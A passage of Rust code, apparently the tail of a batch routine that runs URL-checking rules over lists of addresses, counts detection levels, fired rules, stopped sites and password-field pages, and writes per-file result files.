                    .entry(super::level(&later, false))
                    .or_insert(0) += 1;
                let site = site_of(&url).unwrap_or_default();
                if level > Level::Notice {
                    stopped.insert(site.clone());
                }
                sites.insert(site.clone());
                total += 1;
                *levels.entry(level).or_insert(0) += 1;
                let names: Vec<_> = found.iter().map(|f| f.rule).collect();
                for rule in &names {
                    *rules.entry(*rule).or_insert(0) += 1;
                }
                writeln!(lines, "{level:?}\t{site}\t{}\t{url}", names.join(",")).unwrap();
            }
            println!(
                "{}: {total} addresses {levels:?}; {} of {} sites stopped; with a password field {with_password:?}; {rules:?}",
                file.display(),
                stopped.len(),
                sites.len()
            );
            std::fs::write(file.with_extension("result"), lines).unwrap();
        }
    }
}
